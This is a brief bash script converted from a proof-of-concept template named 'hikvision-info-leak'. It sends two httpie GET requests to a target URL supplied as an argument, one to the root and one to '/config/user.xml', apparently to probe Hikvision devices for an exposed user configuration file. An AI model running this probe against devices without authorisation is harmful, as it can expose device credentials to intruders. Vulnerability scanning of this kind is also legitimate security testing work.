#!/bin/bash
# Converted from pocs\hikvision-info-leak.yml


echo "Using ./bin/httpie.exe to run rule r0..."
./bin/httpie.exe GET "$1/"

echo "Using ./bin/httpie.exe to run rule r1..."
./bin/httpie.exe GET "$1/config/user.xml"
